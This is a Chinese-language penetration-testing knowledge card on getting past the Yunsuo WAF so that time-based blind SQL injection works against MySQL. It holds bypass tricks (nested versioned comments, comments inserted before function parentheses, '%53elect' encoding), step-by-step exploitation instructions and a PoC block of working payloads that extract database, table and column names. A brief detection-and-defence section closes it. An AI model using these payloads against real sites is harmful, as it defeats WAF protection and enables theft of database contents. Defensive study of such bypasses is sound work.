---
id: web-generic-sqli-yunsuo-versioned-comment-time-blind-bypass
title: 云锁 WAF 下 union 无法绕过时转时间盲注：嵌套版本注释判列、函数名与括号拆开、%53elect 藏 select
type: scenario
domain: web
path: web/generic/sqli
technique: yunsuo-versioned-comment-time-blind-bypass
tags:
- sqli
- waf-bypass
- yunsuo
- mysql
- time-blind
- versioned-comment
- inline-comment
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-14'
verification:
  verified_by: V1199
  verified_at: '2026-12-14T00:32:14+08:00'
  notes: 已对照原文及全部6张图片核对；卡片内容与原文payload一致，union未绕过边界已如实标注，与既有云锁union报错卡非同链
url: /docs/web/generic/sqli/web-generic-sqli-yunsuo-versioned-comment-time-blind-bypass/
draft: false
kb_aliases:
- 云锁时间盲注绕过
- database/**/()
- sleep/**/(7)
- /*!50000%53elect*/
- 嵌套版本注释绕 order by
- 函数名与括号拆分
---

## 一句话结论

云锁类关键字 WAF 对 `order by`、`select`、`database()`、`sleep()` 这类「关键字+空白/括号」的连续字面量做正则拦截；当 `union select` 无论怎么变形都绕不过时，可以退回时间盲注：用嵌套版本注释拆开 `order by`、在函数名与 `(` 之间插注释、把 `select` 藏进版本注释并用 `%53` 编码首字母，`if(ascii(substr(...)))` 配合 `sleep` 仍能逐字符外带库名、表名和列名。

## 原理

- **拦截模式**：目标站的 `order by 1` 直接命中云锁拦截页；`/*!order*//*!by*/1`（普通版本注释拆词）仍被拦，说明规则能识别单层 `/*!...*/` 包裹的形态。
- **嵌套版本注释绕过**：`/*!40000/*!30000order*//*!40000/*!30000by*/1` 放行。MySQL 的可执行注释 `/*!NNNNN ... */` 在服务器版本 ≥ NNNNN 时把内容当 SQL 执行，嵌套时逐层展开，最终语义仍是 `order by`；而 WAF 对「`/*!` + 版本号 + 关键字」的正则锚点被嵌套结构打断，不再命中。
- **函数名与括号拆分**：`database()`、`sleep(7)` 被拦，但 `database/**/()`、`sleep/**/(7)`、`database/*!()*/`、`sleep/*!(7)*/` 放行。MySQL 允许函数名与 `(` 之间出现注释；WAF 按 `database(`、`sleep(` 连续字面量匹配，插入注释后邻接关系被破坏。
- **select 的绕过**：`/*!Select*/`、`/*!40000/*!30000select*/`、`/*!50000select*/` 均被拦（规则能匹配注释内的 `select` 字面量）；`/*!50000%53elect*/` 放行。`%53` 是字母 `S` 的 URL 编码：Web 应用（如 PHP）解析 GET 参数时会把 `%53` 解码回 `S`，到达 MySQL 时是 `/*!50000Select*/`，版本注释内容照常执行；而 WAF 在原始/未完整解码的报文上做字面量匹配，看不到连续的 `select` 字符串，形成解码差异。
- **时间盲注外带**：`and` 未被拦截，因此可用 `id=2 and if(ascii(substr(database/**/(),1,1))>120,1,sleep/**/(7))` 构造 oracle——条件为真时延时约 7 秒。表名/列名把子查询整体放进 `substr`，其中 `select` 用 `%53` 编码形态绕过。
- **为什么成立**：WAF 与后端对同一段文本的解析/解码不一致——注释嵌套改变正则锚点、注释插入改变函数名与括号的邻接、URL 解码在 WAF 检查之后由应用完成；MySQL 端最终执行的语义完整保留。

## 触发条件

- 目标部署云锁类关键字型 WAF，按连续字面量正则拦截 SQL 关键字与函数调用。
- 后端为 MySQL，且版本 ≥ 所用版本注释阈值（如 `/*!50000*/` 需 ≥ 5.00.00）。
- `union select` 的各种变形仍被拦截（本例作者未找到可用绕法），但 `and` 放行、`if`/`substr`/`ascii` 可用或可拆分。
- 注入点响应时间可观察，且能区分 WAF 拦截页与正常/延时响应。

## 利用步骤

1. 确认 `and` 未拦：`id=2 and length(database())>1` 可正常判断库名长度，说明布尔条件可用。
2. `order by` 被拦时用嵌套版本注释判列：`id=2 /*!40000/*!30000order*//*!40000/*!30000by*/ 1`，递增数字直到报错确定列数。
3. 尝试 `union select`；若普通版本注释、嵌套版本注释、`select` 编码等形态仍被拦，放弃 union，转时间盲注。
4. 库名逐字符：`id=2 and if(ascii(substr(database/**/(),1,1))>120,1,sleep/**/(7))`，把 `>120` 按二分法逐步收敛，读出每个字符。
5. 表名：`id=2 and if(ascii(substr((/*!50000%53elect*/ table_name from information_schema.tables where table_schema=database/**/() limit 0,1),1,1))>96,1,sleep/**/(5))`；用 `limit m,1` 逐行、逐字符枚举全部表名。
6. 列名：把 `table_name` 换成 `column_name`、`tables` 换成 `columns`，并加 `and table_name='目标表'` 条件。
7. 以响应延迟（5～7 秒）为 oracle 完成外带；秒数按目标网络基线调整，避免抖动误判。

## PoC

```text
# 确认 and 可用并判断库名长度
id=2 and length(database())>1

# order by 判列（嵌套版本注释绕过）
id=2 /*!40000/*!30000order*//*!40000/*!30000by*/ 1

# 库名首字符（条件真则延时 7 秒）
id=2 and if(ascii(substr(database/**/(),1,1))>120,1,sleep/**/(7))

# 表名首字符（select 以 /*!50000%53elect*/ 形态绕过）
id=2 and if(ascii(substr((/*!50000%53elect*/ table_name from information_schema.tables where table_schema=database/**/() limit 0,1),1,1))>96,1,sleep/**/(5))

# 列名首字符
id=2 and if(ascii(substr((/*!50000%53elect*/ column_name from information_schema.columns where table_schema=database/**/() and table_name='xxxx' limit 0,1),1,1))>96,1,sleep/**/(5))
```

说明：`>120`/`>96` 是原文示例阈值，实战用二分逐位收敛；若去掉 `select` 仅剩子查询会返回「无效的SQL语句」，可借此确认 select 是拦截关键字。原文的 union select 尝试未成功，本卡只覆盖已实测成功的时间盲注路径。

## 变体与关联

- [[web-generic-sqli-yunsuo-versioned-comment-nested-keyword-split-bypass]]：同为云锁 WAF 的版本注释拆分绕过，但该链在 sqli-lab 上以 union 联合查询 + updatexml 报错注入完成回显；本卡是 union 不可绕过时退回时间盲注的路径，PoC 与触发条件不同。
- [[web-generic-sqli-blind-filter-bypass-functions]]：`IF`/`SLEEP` 被直接禁用时的替代原语（CASE WHEN/BENCHMARK/GET_LOCK）；本卡的 `if`/`sleep` 是被「函数名+括号」邻接规则拦，拆开括号即恢复原函数。
- [[web-generic-sqli-ai-waf-mysql-versioned-comment-bypass]]：同一「版本注释解析差异」原理在 AI/语义 WAF 上的应用。
- [[web-generic-sqli-yunsuo-garbage-padding-length-bypass]]：云锁的长度维度绕过，与本卡的语法拆分可叠加使用。
- 变体：`database/*!()*/`、`sleep/*!(7)*/` 与 `/**/` 拆法等价；`select` 也可试其他字符的 URL 编码（如 `%73elect`）或大小写混写，取决于 WAF 的解码策略。
- 边界：若 WAF 先完整 URL 解码再匹配、或把 `/*!...*/` 内容按代码归一化后再检查，本卡手法失效；`union select` 能否绕过取决于具体规则版本，本卡不覆盖。

## 检测与防御

- **WAF 规则侧**：匹配前先完整 URL 解码，并把 MySQL 可执行注释按代码展开后再匹配；对嵌套 `/*!`、`函数名+注释+括号`、关键字内 `%XX` 编码等形态单独告警。
- **应用侧**：参数化查询/预编译从根上消除注入；关闭详细 SQL 报错回显；数据库账号最小权限，限制 `information_schema` 访问。
- **检测**：请求参数中出现 `%53elect` 等关键字内编码、`/*!` 嵌套结构、`/**/(` 拆函数调用；同一参数高频请求且响应时长呈 5～7 秒阶梯；`if(ascii(substr` 组合特征串。
